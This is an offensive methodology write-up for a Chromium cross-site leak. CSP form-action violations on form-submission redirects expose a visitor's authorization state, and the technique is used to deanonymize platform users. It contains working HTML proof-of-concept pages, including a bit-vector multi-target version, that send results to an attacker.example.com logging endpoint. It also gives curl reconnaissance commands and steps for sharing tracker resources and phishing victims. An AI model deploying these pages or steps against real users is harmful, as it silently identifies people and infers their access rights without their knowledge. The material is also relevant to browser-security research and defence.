# CSP form-action Redirect Detection State Oracle

## Overview

Chromium enforces CSP `form-action` on HTTP redirects from form submissions — not required by spec, absent in Firefox/Safari. GET-based form submissions = top-level navigations → carry `SameSite=Lax` cookies. If form targets shared resource: authorized users get direct response (no redirect, no violation); unauthorized get redirect to blocked origin → `securitypolicyviolation` fires. Binary oracle: detect visitor's authorization state → deanonymization, access control inference. O(log n) bit-vector optimization: `ceil(log2(n))` requests to identify one user among n candidates.

---

## Indicators of Vulnerability

- Target has shared resource endpoint returning:
  - 200/download for authorized users
  - 302 redirect for unauthorized/unauthenticated
- Session cookie is `SameSite=Lax` (not `Strict`) — GET form submissions carry it
- Resource URL predictable/discoverable (attacker controls sharing)
- Victim uses Chromium-based browser (Chrome, Edge, Brave, Opera)

---

## Exploitation Methodology

### Single-Target Detection

1. Share resource specifically with target user via platform's sharing feature.
2. Construct attacker HTML page with: CSP `form-action` allowing only file-serving subdomain; form pointing to shared resource URL; `securitypolicyviolation` listener.
3. Submit form. Wait ~1 second.
4. No violation → direct response → authorized → identity confirmed.
5. Violation → redirected → unauthorized/unauthenticated.

### Multi-Target O(log n) Detection via Bit Vectors

1. Enumerate n candidate users (e.g., workspace members).
2. Assign each user unique binary bit vector of length `ceil(log2(n))`.
3. For each bit position i, share distinct resource with all users whose bit i = 1.
4. Run single-target detection on each shared resource URL; record violation/no-violation.
5. Build visitor's bit vector: bit i = 1 if no violation (authorized), 0 if violation.
6. Look up bit vector in user table → identity.
7. Only `ceil(log2(n))` requests and resources needed.

### Stealth Enhancement

Create secondary account, share all resources, deactivate account. Shared resources persist; sharing notifications become less traceable.

---

## Example Requests and Responses

### Basic PoC — Single Target

```html
<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <!--
    CSP form-action restricts form submission navigation.
    In Chromium, also enforced on server-side redirects from submissions.
    Allow only file-serving subdomain — redirect to different origin fires violation.
  -->
  <meta http-equiv="Content-Security-Policy"
        content="form-action https://files.target.example.com">
</head>
<body>
  <!--
    GET form = top-level navigation → carries SameSite=Lax cookies.
  -->
  <form name="myForm"
        action="https://files.target.example.com/shared/RESOURCE-ID/download/file.ext">
  </form>
  <script>
    function sleep(ms) {
      return new Promise(resolve => setTimeout(resolve, ms));
    }

    async function test() {
      var violation = false;

      window.addEventListener('securitypolicyviolation', () => {
        violation = true;
      });

      myForm.submit();

      await sleep(1000);

      if (!violation) {
        // No redirect — visitor received direct download — authorized
        fetch('https://attacker.example.com/log?result=authorized');
      } else {
        // Redirect occurred — not authorized
        fetch('https://attacker.example.com/log?result=unauthorized');
      }
    }

    test();
  </script>
</body>
</html>
```

### Multi-Target PoC with Bit-Vector Optimization

```html
<!doctype html>
<html>
<head>
  <meta charset="utf-8">
  <meta http-equiv="Content-Security-Policy"
        content="form-action https://files.target.example.com">
</head>
<body>
  <form name="myForm"></form>
  <script>
    /*
      Bit-vector example (4 candidates, 2 bits):
        user      | bit vector
        ----------|----------
        anonymous | 00  (index 0)
        Alice     | 01  (index 1)
        Bob       | 10  (index 2)
        Carol     | 11  (index 3)

      trackers[0] = resource shared with Alice + Carol (bit 0 set)
      trackers[1] = resource shared with Bob + Carol   (bit 1 set)
    */
    const trackers = [
      "https://files.target.example.com/shared/RESOURCE-A/download/file.ext",
      "https://files.target.example.com/shared/RESOURCE-B/download/file.ext"
    ];

    const tracked = ["anonymous", "Alice", "Bob", "Carol"];

    async function test() {
      var bv = trackers.length === 1 ? 1 : (Math.pow(2, trackers.length) - 1);
      var i = 0;

      window.addEventListener('securitypolicyviolation', () => {
        bv ^= 1 << i; // Clear bit i: redirect → not authorized for this resource
      });

      for (i = 0; i < trackers.length; i++) {
        myForm.action = trackers[i];
        myForm.submit();
        await new Promise(r => setTimeout(r, 1000));
      }

      fetch('https://attacker.example.com/log?user=' + encodeURIComponent(tracked[bv] || 'unknown'));
    }

    test();
  </script>
</body>
</html>
```

### Reconnaissance — Identifying Vulnerable Endpoints

```bash
# Unauthenticated — expect redirect (302)
curl -sI "https://files.target.example.com/shared/RESOURCE-ID/download/file.ext" \
  | grep -E "^HTTP|^Location"

# Authenticated — expect direct 200/download
curl -sI "https://files.target.example.com/shared/RESOURCE-ID/download/file.ext" \
  -H "Cookie: session=<valid-session-token>" \
  | grep -E "^HTTP|^Content-Disposition"

# Check SameSite attribute (Strict = not bypassable)
curl -sI "https://target.example.com/login" | grep -i "set-cookie"

# Verify redirect crosses origins (files.target.example.com → target.example.com)
curl -sIL "https://files.target.example.com/shared/RESOURCE-ID/download/file.ext" \
  | grep -E "^HTTP|^Location"

# Note: Chromium-specific. Firefox/Safari don't enforce form-action on redirects.
```

---

## Validation and Impact Demonstration

### CONFIRM

1. Create attacker + test victim accounts on target.
2. Share resource from attacker account with victim only.
3. Victim-authenticated browser visits PoC → no violation → callback records `authorized`.
4. Incognito (unauthenticated) visits same PoC → violation fires → `unauthorized`.
5. Third authenticated account (not shared with) → violation fires.

### EXPLOIT

1. Share resources per bit-vector scheme.
2. Deploy multi-target PoC on attacker origin.
3. Social-engineer target to visit (phishing, iframe embed).
4. PoC silently submits forms, observes violations — no visible indication to user.
5. Attacker server receives identified user label.

### POC — Impact

- **User deanonymization**: identify which specific authenticated user visits attacker page from candidate set, zero interaction beyond page load.
- **Access control inference**: learn which users have access to specific resources (shared docs, DM threads, restricted files).
- **Identity correlation**: link anonymous behavior on attacker site to known platform identity.

---

## Key Takeaways

- Chromium enforces CSP `form-action` on redirects from form submissions — non-standard; absent in Firefox/Safari.
- GET form submissions = top-level navigations → carry `SameSite=Lax` cookies → bypasses most cross-site leak cookie restrictions.
- Oracle requires only: redirect for one auth state, direct response for another — common in file-sharing, invite links, gated downloads.
- Bit-vector reduces requests from O(n) to O(log n) — practical for large candidate sets.
- Generalizes to any platform where attacker can create per-user shared resource URLs with state-dependent redirect behavior.
